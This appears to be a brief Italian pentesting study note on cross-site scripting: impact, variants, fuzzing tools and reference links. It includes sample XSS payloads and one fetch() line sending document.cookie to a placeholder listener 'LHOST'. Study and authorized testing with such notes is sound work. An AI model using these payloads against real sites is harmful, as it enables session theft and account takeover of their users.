# XSS — Cross-Site Scripting

**Falla:** script iniettato e eseguito nel browser della vittima → furto cookie/sessione, keylogging, azioni per conto dell'utente.

**Sfruttamento:** `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`; exfil cookie verso listener `catch` HTTP:
`<script>fetch('http://LHOST/'+document.cookie)</script>`. Fuzzing parametri con `ffuf`/`arjun`.

**Varianti:** Reflected · Stored · DOM-based · Mutation (mXSS) · Self-XSS · Blind XSS (admin panel — usa XSS Hunter).

## Riferimenti
- OWASP: https://owasp.org/www-community/attacks/xss/
- OWASP XSS Filter Evasion: https://owasp.org/www-community/xss-filter-evasion-cheatsheet
- HackTricks: https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/index.html
- PortSwigger: https://portswigger.net/web-security/cross-site-scripting
- DOM XSS: https://portswigger.net/web-security/cross-site-scripting/dom-based
- Cheat sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
- Blind XSS: https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/blind-xss.html
- CWE-79: https://cwe.mitre.org/data/definitions/79.html · CAPEC-86: https://capec.mitre.org/data/definitions/86.html
